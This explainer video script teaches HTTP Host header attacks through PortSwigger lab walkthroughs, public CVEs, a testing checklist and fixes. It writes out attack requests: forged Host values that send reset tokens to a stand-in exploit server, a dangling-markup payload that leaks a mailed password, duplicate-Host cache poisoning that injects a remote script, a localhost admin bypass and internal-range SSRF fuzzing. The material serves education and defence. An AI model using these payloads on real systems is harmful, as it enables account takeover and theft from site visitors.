<!--
SOURCES (all fetched 2026-12-08; every CVE, date, version, lab name and mechanic below traces to one of these)
1. https://portswigger.net/web-security/host-header
   - Host is a mandatory request header as of HTTP/1.1; virtual hosting and intermediary routing;
     attack classes (password reset poisoning, cache poisoning, classic server-side bugs,
     authentication bypass, virtual host brute force, routing-based SSRF, connection state);
     preventions: relative URLs, configured base URL, Host allowlist (Django ALLOWED_HOSTS),
     do not support X-Forwarded-Host, whitelist upstream domains, keep internal vhosts off
     public servers.
2. https://portswigger.net/web-security/all-topics — "HTTP Host header attacks 7 Labs";
   https://portswigger.net/web-security/all-labs — all seven named labs confirmed.
3. Lab pages (PortSwigger Web Security Academy), fetched individually for exact mechanics:
   - /web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning
   - /web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup
   - /web-security/host-header/exploiting/lab-host-header-authentication-bypass
   - /web-security/host-header/exploiting/lab-host-header-routing-based-ssrf
   - /web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing
   - /web-security/host-header/exploiting/lab-host-header-host-validation-bypass-via-connection-state-attack
   - /web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests
4. NVD, CVE-2017-8295 (published 4 May 2017): WordPress through 4.7.4 "relies on the Host HTTP
   header for a password-reset e-mail message"; CWE-640 Weak Password Recovery Mechanism.
   https://nvd.nist.gov/vuln/detail/cve-2017-8295
5. TYPO3-CORE-SA-2021-015, 5 October 2021, CVE-2021-41114: host spoofing because absolute URLs
   are generated from the HTTP Host header; regression of CVE-2014-3941 where
   trustedHostsPattern stopped being evaluated; fixed in TYPO3 11.5.0.
   https://news.typo3.com/security/advisory/typo3-core-sa-2021-015
6. NVD, CVE-2021-21510 (published 8 March 2021): Dell iDRAC8 before 2.75.100.75, host header
   injection: "injecting arbitrary 'Host' header values to poison a web-cache or trigger
   redirections"; CVSS 3.1 base 6.1.
   https://nvd.nist.gov/vuln/detail/cve-2021-21510
7. James Kettle, "Practical Web Cache Poisoning", PortSwigger Research, published 9 August 2018:
   cache keys; Red Hat X-Forwarded-Host -> og:image canary; unity3d.com X-Host -> script import
   in a Varnish-cached page; Goodhire X-Forwarded-Host -> HubSpot response cached by Cloudflare.
   https://portswigger.net/blog/practical-web-cache-poisoning

GATE NOTES / CAVEATS
- No CVE number is spoken for the dangling-markup or cache labs; they are lab mechanics only.
- The Kettle site examples are quoted from his 2018 write-up; the paper describes them as
  vulnerabilities he found and reported, not as public incident disclosures.
- Dell CVSS score is 6.1 (medium) and is not spoken; only the advisory's wording is paraphrased.
- Gate run 2026-12-08: all 7 lab names present in this script matched the academy's own lab
  pages (title and solution steps); NVD/TYPO3/Kettle facts matched the named sources; the
  "7 Labs" count matched the all-topics index.
-->

# HTTP Host Header Attacks — Explainer Video Script

## Production notes

- **Runtime target:** 8:48 (within 8:00–9:00 target; ~1,258 spoken words at ~143 wpm plus two 6-second quiz holds).
- **Visual style:** Dark theme (palette and styling owned by the visual designer); 2D flat vector diagrams, HTTP request inspectors, cache and proxy node maps, email clients, access logs, and full-frame quiz cards. All directions are strictly structural and motion-based.
- **Layout zones:**
  - `FULL`: full-frame vector diagram, real-world disclosure timeline, verification checklist, or architecture map.
  - `L/R SPLIT`: left panel holds the client request, Host header, or exploit payload; right panel holds the cache, load balancer, back-end response, or access log.
  - `LOWER THIRD`: concise routing invariant, boundary warning, or defense rule pinned along the bottom strip over the main canvas.
  - `QUIZ CARD`: full-frame multiple-choice card with a question, 3 numbered options, a 6-second hold, and the reveal.
- **Recurring diagram asset:** **The Routing Stack** (`[Browser] -> [Host header] -> [CDN cache] -> [Load balancer] -> [Back-end vhost] -> [Absolute URL]`), constructed once in Part 1 and re-highlighted across Parts 2, 3, 4, 5, and 6 with each flaw's exact hop marked.
- **PortSwigger lab walkthrough:** *Basic password reset poisoning* (from the seven-lab HTTP Host header attacks track).

## Part 1 — Cold open, real-world impact, and where Host is read (0:00–1:52)

**[0:00–0:26] FULL — Cold open: resetting carlos's password with one header**
VISUAL: Left, the `PortSwigger` `WEB SECURITY ACADEMY` card (`APPRENTICE`) `Lab: Basic password reset poisoning`, request `POST /forgot-password HTTP/1.1`, `Host: EXPLOIT-SERVER.net`, `username=carlos`. Middle, the mailbox with `From: no-reply@EXPLOIT-SERVER.net`, `https://EXPLOIT-SERVER.net/forgot-password?temp-forgot-password-token=8f2c...`. Right, the exploit server access log `GET /forgot-password?temp-forgot-password-token=8f2c...`, then the login page `Signed in as: carlos`.
DIRECTION: Compose the request, swap the Host value, send it, follow the mailed link into the access log, then cut to carlos's account page.
DIALOGUE: "A password reset form takes one field, the username. Send it for carlos, but change one header, Host, to the attacker's domain. The app builds the reset link from that header and mails it. Carlos clicks, the token lands in the attacker's access log, and the attacker sets a new password. The server did nothing wrong by its own logic. It believed a header the client wrote."

**[0:26–1:04] FULL — Real-world impact: WordPress, Dell iDRAC, TYPO3**
VISUAL: Three columns. 2017: `NVD` `CVE-2017-8295` `Published May 04, 2017`, `WordPress through 4.7.4`, quote `relies on the Host HTTP header for a password-reset e-mail message`, `CWE-640`. March 2021: `Dell` `CVE-2021-21510` `iDRAC8 < 2.75.100.75`, quote `injecting arbitrary 'Host' header values to poison a web-cache or trigger redirections`. October 2021: `TYPO3-CORE-SA-2021-015` `CVE-2021-41114` `5 October 2021`, `trustedHostsPattern`, `absolute URLs`, `fixed in 11.5.0`.
DIRECTION: Resolve each column top-down, then land the three dates on a shared timeline rail beneath them.
DIALOGUE: "The pattern has a paper trail. CVE two thousand seventeen eight two nine five describes WordPress through four point seven point four building password reset mail from the Host header, classed as CWE six forty, weak password recovery. In March two thousand twenty one, Dell patched iDRAC eight under CVE two thousand twenty one two one five one zero, where a forged Host could poison a web cache or trigger redirects. And in October two thousand twenty one, TYPO3 shipped eleven point five point zero for CVE two thousand twenty one four one one one four, a regression where the trusted hosts setting stopped being checked and absolute URLs were built from the client's Host."

**[1:04–1:32] L/R SPLIT — Building The Routing Stack and the apartment mailroom**
VISUAL: Across the top rail, six nodes assemble the recurring diagram `The Routing Stack`: `[Browser] -> [Host: shop.example.com] -> [CDN cache] -> [Load balancer] -> [Back-end vhost] -> [Absolute URL]`. Left panel illustrates one street address with mailboxes `1A`, `4B`, `7C` and an envelope reading `Apt 4B`. Right panel shows the same IP `203.0.113.10` serving `shop.example.com`, `admin.internal`, and `blog.example.com`.
DIRECTION: Build the six nodes left to right and pin them; light each node as the mailroom analogy on the left and the shared-IP vhost list on the right line up with it.
DIALOGUE: "Picture an apartment building with one street address and a hundred mailboxes. The envelope says apartment four B, and the mailroom slides it under that door without asking who wrote the envelope. HTTP works the same way. One IP address fronts a cache, a load balancer and several back ends, and the Host header is the apartment number. Whoever writes the envelope picks the door."

**[1:32–1:52] LOWER THIRD — Host is input, not identity**
VISUAL: `The Routing Stack` centered, with `Host: shop.example.com` boxed and a stamp reading `client-controlled`. Lower-third strip reads: `HTTP/1.1 made Host mandatory; nothing makes it trustworthy`.
DIRECTION: Pulse the Host node, stamp it, then slide in the lower-third banner.
DIALOGUE: "HTTP one point one made Host mandatory, and every browser, proxy, and script can rewrite it. PortSwigger's guidance is blunt: the flaw is the assumption that the header is not user controlled. Cache, balancer, and app each read it, and none of them has to agree."

## Part 2 — Password reset poisoning and the first lab (1:52–3:36)

**[1:52–2:26] L/R SPLIT — The absolute URL is the vulnerability**
VISUAL: Left panel code: `$host = $_SERVER['HTTP_HOST'];`, `$link = "https://$host/forgot-password?token=$token";`, `mail($user, "Reset", $link);`. Right panel the assembled mail: `https://shop.example.com/forgot-password?token=9c1e...` above an arrow that rewrites only the domain to `https://EXPLOIT-SERVER.net/forgot-password?token=9c1e...`.
DIRECTION: Trace the three code lines, then assemble the link, then swap the domain while the token stays fixed.
DIALOGUE: "Password reset poisoning is the cleanest demonstration. The app needs an absolute URL, so it reads Host, appends slash forgot password, and adds the token. Nothing in that flow looks unusual, which is why the bug survives code review. A single helper function, a single config line, and the domain in the mail belongs to whoever sent the request. The link is correct, the token is real, and only the domain is the attacker's."

**[2:26–3:06] L/R SPLIT — Walkthrough: Basic password reset poisoning**
VISUAL: The `PortSwigger` card (`APPRENTICE`) `Lab: Basic password reset poisoning` with `carlos will carelessly click on any links in emails`. `proxy · HTTP history`: `POST /forgot-password`, `GET /email`, `GET /forgot-password?temp-forgot-password-token=...`. Repeater tab: `Host: EXPLOIT-SERVER.net`, `username=carlos`. Exploit server access log: `GET /forgot-password?temp-forgot-password-token=5d7a...`. Banner `Signed in as: carlos`, `LAB SOLVED`.
DIRECTION: Card, then the history table, then the Repeater edit with Host boxed, then the access-log row, then the login banner.
DIALOGUE: "PortSwigger's basic password reset poisoning lab walks it end to end. Request a reset for your own account and read the mail. The link carries temp forgot password token. In Repeater, swap Host for your exploit server, change username to carlos, and send. Carlos clicks, your access log records the token, and you paste it into the genuine reset URL. The mail was never forged. Only the domain inside it moved. One header from account takeover."

**[3:06–3:36] QUIZ CARD — Quiz 1: a validated Host and a forwarded one**
VISUAL: Full-frame quiz card. Question: `A front end validates Host against the app's own domain. The framework then prefers X-Forwarded-Host whenever it is present, and builds reset links from that value. Which request poisons the link?` Options: `1) Host: exploit.net, with no forwarded header`, `2) Host: app.example.com plus X-Forwarded-Host: exploit.net`, `3) Both are rejected because Host validation ran first`.
DIRECTION: Hold 2 seconds, slide in the three options, run a 6-second radial countdown, dim options 1 and 3, lock a checkmark onto option 2.
DIALOGUE: "Quick check. A front end validates Host against the app's own domain, but the framework prefers X Forwarded Host when it exists. Which request poisons the reset link? Six seconds. Option two: a valid Host plus an attacker controlled forwarded host, because the second header never passed the same check. The edge saw a valid Host and moved on."

## Part 3 — Routing, authentication, and SSRF (3:36–5:26)

**[3:36–4:12] L/R SPLIT — Host header authentication bypass**
VISUAL: `Lab: Host header authentication bypass` (`APPRENTICE`). Browser `/robots.txt` shows `Disallow: /admin`. `GET /admin` -> `denied`, message `Admin panel: local users only`. Repeater: `GET /admin` with `Host: localhost` -> `admin panel` and the admin table `carlos | delete`. Then `GET /admin/delete?username=carlos` -> `deleted`.
DIRECTION: robots.txt, the denied page, the Host edit to localhost, the admin panel, then the delete request.
DIALOGUE: "Routing is the second half of the story. In the authentication bypass lab, robots dot txt points at slash admin, and slash admin answers that the panel is for local users only. Send the same request with Host localhost, and the back end treats you as local. The access check was a string comparison against a header you control. No password, no token, no exploit file, just a word. One GET to slash admin slash delete removes carlos."

**[4:12–4:52] L/R SPLIT — Routing-based SSRF into the intranet**
VISUAL: `Lab: Routing-based SSRF` (`PRACTITIONER`). `The Routing Stack` highlights `[Host header] -> [Load balancer]`. Request `Host: a1b2.oastify.com` then Collaborator interaction `HTTP GET /`. Intruder `Host: 192.168.0.§0§`, `From: 0 To: 255 Step: 1`, results table with one `302` row `Location: /admin`. Repeater `GET /admin` -> `200`, admin table `carlos | delete`.
DIRECTION: Collaborator hit first, then the Intruder grid filling, then the single 302 row expanding into the admin panel.
DIALOGUE: "Push the same trick inward. Replace Host with a Collaborator domain and watch the middleware fetch it, which proves the header drives an outbound request. Then fuzz the last octet of one nine two dot one six eight dot zero from zero through two five five. One address answers with a three zero two to slash admin, an intranet panel that was never meant to face the internet. That is routing based SSRF, and the only input was Host."

**[4:52–5:26] L/R SPLIT — Absolute URIs and connection state**
VISUAL: Left: `GET https://LAB-ID.web-security-academy.net/ HTTP/1.1` with `Host: 192.168.0.1`, annotation `front end validates the URI, not Host`, then `GET https://LAB-ID.web-security-academy.net/admin` -> `200`. Right: tab group `tab 1` `GET /` `Host: LAB-ID...` then `tab 2` `GET /admin` `Host: 192.168.0.1`, one socket icon spanning both, annotation `validation happened once, on request one`.
DIRECTION: Show the absolute-URI request bypass, then the two-tab group sharing one socket, with the Host validation badge lighting only on tab one.
DIALOGUE: "Two parser tricks widen it. Put an absolute URL in the request line, and some front ends validate the host from that URI and stop checking Host, so the back end routes wherever Host points. And if the front end validates only the first request on a keep alive connection, send a harmless request with the real host, then the admin request with Host one nine two dot one six eight dot zero dot one down the same socket."

## Part 4 — Poisoning mail and caches (5:26–7:32)

**[5:26–5:58] L/R SPLIT — Dangling markup in the reset email**
VISUAL: `Lab: Password reset poisoning via dangling markup` (`EXPERT`). Raw email HTML: `...href='https://LAB-ID.web-security-academy.net:PORT/forgot-password'`, then the injected request `Host: LAB-ID.web-security-academy.net:'<a href="//EXPLOIT-SERVER.net/?`, and the raw mail with most content missing. Access log: `GET /?/login'>[...New password: k4t9...]`.
DIRECTION: Show the single-quoted attribute, break out of it with the port payload, watch the rest of the mail collapse into the dangling href, then the log entry carrying the password.
DIALOGUE: "The last reset bug hides in the mail body. This lab no longer mails a token. It mails a new password, and it sanitises the rendered email with DOMPurify but not the raw HTML view. The Host header accepts an arbitrary port, and that port is echoed inside a single quoted link attribute. Put a quote and an anchor in the port, and everything after it, including the new password, becomes part of a URL to your exploit server. The mail scanner fetches it, and the password lands in your log. There is no token to steal; the password itself is the payload."

**[5:58–6:30] L/R SPLIT — Cache poisoning via ambiguous requests**
VISUAL: `Lab: Web cache poisoning via ambiguous requests` (`PRACTITIONER`). Request `GET /?cb=123` with two headers `Host: LAB-ID.web-security-academy.net` and `Host: EXPLOIT-SERVER.net`. Two panels: `hop A trusts: first Host` -> `keeps page`, `hop B trusts: second Host` -> `<script src="https://EXPLOIT-SERVER.net/resources/js/tracking.js"></script>`. Second send returns `X-Cache: hit`, then a visitor's browser loads the script.
DIRECTION: Send the duplicated request, split it into the two readers, show the poisoned script tag, then the cache hit badge and the visitor fetch.
DIALOGUE: "The cache is the next delivery system. A cache stores a response under a key, often just the path, and serves it to everyone for the next minute or hour. In the ambiguous requests lab, send two Host headers. One hop trusts the first header and keeps the page, another trusts the second and writes your exploit server into a script tag. Request it twice for a cache hit, and every visitor loads your JavaScript."

**[6:30–7:04] L/R SPLIT — Kettle's 2018 cache poisoning, three real sites**
VISUAL: Banner `James Kettle` `Practical Web Cache Poisoning` `9 August 2018`. Three stacked request/response pairs. Red Hat: `GET /en?cb=1` `Host: www.redhat.com` `X-Forwarded-Host: canary` -> `<meta property="og:image" content="https://canary/cms/social.png">`. Unity: `GET /` `Host: unity3d.com` `X-Host: portswigger-labs.net` -> `<script src="https://portswigger-labs.net/sites/files/foo.js"></script>`, `Via: 1.1 varnish-v4`. Goodhire: `GET /` `Host: www.goodhire.com` `X-Forwarded-Host: portswigger-labs-4223616.hs-sites.com` -> `<script>alert(document.domain)</script>`, `CF-Cache-Status: HIT`.
DIRECTION: Land the paper banner, then resolve Red Hat, Unity, and Goodhire in sequence, each pair collapsing into the poisoned output line.
DIALOGUE: "James Kettle's two thousand eighteen paper made this mainstream. On Red Hat's homepage, a canary in X Forwarded Host appeared inside the Open Graph image URL. On unity three d dot com, an X Host header rewrote a script import, and the Varnish cache served it to everyone. On Goodhire, an X Forwarded Host pointing at a HubSpot site got Cloudflare to cache attacker JavaScript under the real domain. One header family, three different caches."

**[7:04–7:32] QUIZ CARD — Quiz 2: filling the cache**
VISUAL: Full-frame quiz card. Question: `A CDN keys on path only and validates Host at the edge. It forwards X-Forwarded-Host to the origin, which prints that value in an Open Graph URL. Which request gets an exploit cached?` Options: `1) Host: evil.com, sent once`, `2) Host: site.com plus X-Forwarded-Host: evil.com, sent twice`, `3) A POST with no Host header at all`.
DIRECTION: Hold 2 seconds, slide in the options, run the 6-second radial countdown, dim options 1 and 3, lock a checkmark onto option 2.
DIALOGUE: "Next check. A CDN keys on path only, validates Host at the edge, and passes X Forwarded Host to the origin, which prints it in an Open Graph URL. Which request gets an exploit cached? Six seconds. Option two: send the valid Host with an attacker forwarded host twice, fill the cache, then wait for visitors."

## Part 5 — Verification and the fix (7:32–8:26)

**[7:32–8:00] FULL — Host header verification checklist**
VISUAL: Full-screen card titled `Host Header Verification Checklist` with six unticked rows: `1. Swap Host for a Collaborator domain; confirm an outbound fetch`, `2. Send an absolute URI in the request line and vary Host`, `3. Send duplicate Host headers`, `4. Add X-Forwarded-Host, X-Host, X-Original-URL`, `5. Fuzz the internal 192.168.0.0/24 range`, `6. Request a password reset with a forged Host`.
DIRECTION: Fade in all six rows unticked, then lock a checkmark into each box as its clause finishes.
DIALOGUE: "Audit with six probes. Swap Host for a Collaborator domain and watch for an outbound fetch. Send an absolute URI in the request line with a different Host. Duplicate the Host header, then add X Forwarded Host, X Host, and X Original URL. Fuzz the last octet of one nine two dot one six eight dot zero from zero through two five five. And request a password reset with a forged Host every time."

**[8:00–8:26] L/R SPLIT — Fixing the stack, hop by hop**
VISUAL: `The Routing Stack` with shield badges on `[CDN cache]`, `[Load balancer]`, and `[Absolute URL]`. Left panel: `base_url = https://shop.example.com (config, not Host)`, `relative links only`, `ALLOWED_HOSTS = ['shop.example.com']`, `strip X-Forwarded-Host at the edge`, `route only to allowlisted upstreams`. Right panel: `403 invalid Host`, `do not expose admin.internal on the public IP`, `cache key includes scheme + host + path`.
DIRECTION: Snap shields onto the three nodes, then illuminate the config list on the left and the enforcement responses on the right.
DIALOGUE: "The fix is configuration, not cleverness. Never build absolute URLs from Host: set one canonical base URL and use relative links. Validate Host against an allowlist, which is Django's allowed hosts setting. Strip X Forwarded Host at the edge, route only to whitelisted upstreams, and keep internal admin virtual hosts off the public IP. If the cache key omits the host, fix the cache too. Then test that a forged Host is rejected, not reflected."

## Part 6 — Recap (8:26–8:48)

**[8:26–8:48] FULL — Recap: one string picks the door**
VISUAL: Full-frame return of `The Routing Stack` with all flaw markers cleared and four callouts beneath: `1. Host is client input on every request`, `2. Absolute URLs built from Host leak tokens to the attacker`, `3. Cache and back end must read the same Host, or the cache is a weapon`, `4. Validate against an allowlist and configure one base URL`.
DIRECTION: Illuminate each node left to right, lock shield icons onto every hop, hold the completed stack for 3 seconds, then cut to end card.
DIALOGUE: "Every host header bug is a trust problem disguised as routing. The client writes the envelope, and the cache, the balancer, and the app all read it. Any disagreement between them is an exploit. Validate the header, configure the base URL, and stop letting one string pick the door. And make the cache key include the host, or none of it holds."
